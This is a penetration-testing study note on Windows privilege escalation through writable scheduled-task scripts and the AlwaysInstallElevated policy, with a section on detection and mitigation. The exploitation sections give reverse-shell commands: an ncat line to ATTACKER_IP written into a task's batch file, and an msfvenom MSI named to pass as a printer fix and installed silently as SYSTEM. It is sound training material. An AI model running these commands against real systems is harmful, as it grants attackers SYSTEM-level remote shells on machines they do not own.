---
title: "Scheduled Tasks & Installer Abuse"
created: 2026-03-11
updated: 2026-12-25
type: technique
tags: [privesc, technique, windows]
---

Two quick checks for Windows privilege escalation: scheduled tasks that run a file you can change, and a Windows Installer policy that lets any user install packages as SYSTEM.

## Scheduled Tasks

A scheduled task consists of a definition (trigger, action and account) and the file that it runs, and the two have separate permissions. If a standard user can write to the file, the task runs that user's code under its configured account, often SYSTEM.

![Scheduled task hijack: the task's definition is protected, but the script it runs isn't. You change the script, the scheduler starts it on time, and it runs with the task's account](../../Attachments/figures/scheduled-task-script-hijack.svg)

### Enumeration

List all scheduled tasks:

```cmd
schtasks /query /fo list /v
```

For a specific task:

```cmd
schtasks /query /tn <taskname> /fo list /v
```

Key fields to check:

| Field | Meaning |
|-------|---------|
| **Run As User** | Account of the task. Look for SYSTEM or an administrator |
| **Task To Run** | Program or script to check for write access |
| **Next Run Time** | Time until the next run, unless you can start the task yourself |

### Exploitation

Check if you can write to the binary:

```
icacls <task_to_run_path>
```

If `BUILTIN\Users` has `(F)` (full) or `(M)` (modify) permissions, keep a copy, then replace the script with a reverse shell. For a `.bat` task:

```cmd
copy D:\jobs\cleanup.bat D:\jobs\cleanup.bak
echo C:\Windows\Temp\ncat.exe ATTACKER_IP 7443 -e cmd.exe > D:\jobs\cleanup.bat
```

Then wait for the task to fire (or manually trigger if you have permissions):

```
schtasks /run /tn <taskname>
```

---

## AlwaysInstallElevated

An MSI package started by a standard user normally installs with that user's rights. The policy `AlwaysInstallElevated` makes Windows Installer run packages with SYSTEM privileges for every user. It takes effect only if the registry value is `1` in both the machine hive (HKLM) and the user hive (HKCU).

![AlwaysInstallElevated: Windows Installer checks the machine value and the user value, and only if both are 1 does a user's MSI run as SYSTEM](../../Attachments/figures/always-install-elevated.svg)

### Check

Query both values. A standard user can't change the machine value:

```
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer
```

Look for `AlwaysInstallElevated REG_DWORD 0x1`.

If HKLM has it and HKCU doesn't, set the user value yourself. Any user can write to their own hive:

```
reg add HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated /t REG_DWORD /d 1 /f
```

### Exploitation

Generate a malicious MSI:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=7443 -f msi -o printer-fix.msi
```

Transfer to target, then run silently:

```
msiexec /quiet /qn /i C:\Windows\Temp\printer-fix.msi
```

`/quiet` and `/qn` both suppress the installer UI. The payload runs as SYSTEM.

---

## Detection and Mitigation

- **Scheduled tasks** — keep task scripts in folders only administrators can write to, and run tasks under the least privileged account that works. ATT&CK **T1053.005**
- **What the logs miss** — events 4698 and 4702 record a task that is created or updated. Replacing the script behind it changes no task, so neither event appears. Watch writes to the script folder instead, with a file audit rule (4663) or Sysmon event 11, and compare hashes
- **AlwaysInstallElevated** — leave the policy unset or disabled in both hives. Its own documentation warns that turning it on is as good as making every user an administrator. ATT&CK **T1218.007** covers malicious MSI files run through `msiexec`

---

## Related Notes

- [[Windows Services]] — service-based privilege escalation
- [[Abusing Windows Privileges]] — dangerous privilege abuse (SeBackup, SeTakeOwnership, SeImpersonate)
- [[Windows Event IDs & Attack Patterns]] — 4698 and the audit policy it needs

## References

- [Microsoft Learn: AlwaysInstallElevated](https://learn.microsoft.com/en-us/windows/win32/msi/alwaysinstallelevated)
- [Microsoft Learn: Event 4698](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4698)
- [Microsoft Learn: schtasks query](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-query)
- Based on: TryHackMe, [*Windows Privilege Escalation*](https://tryhackme.com/room/windowsprivesc20)
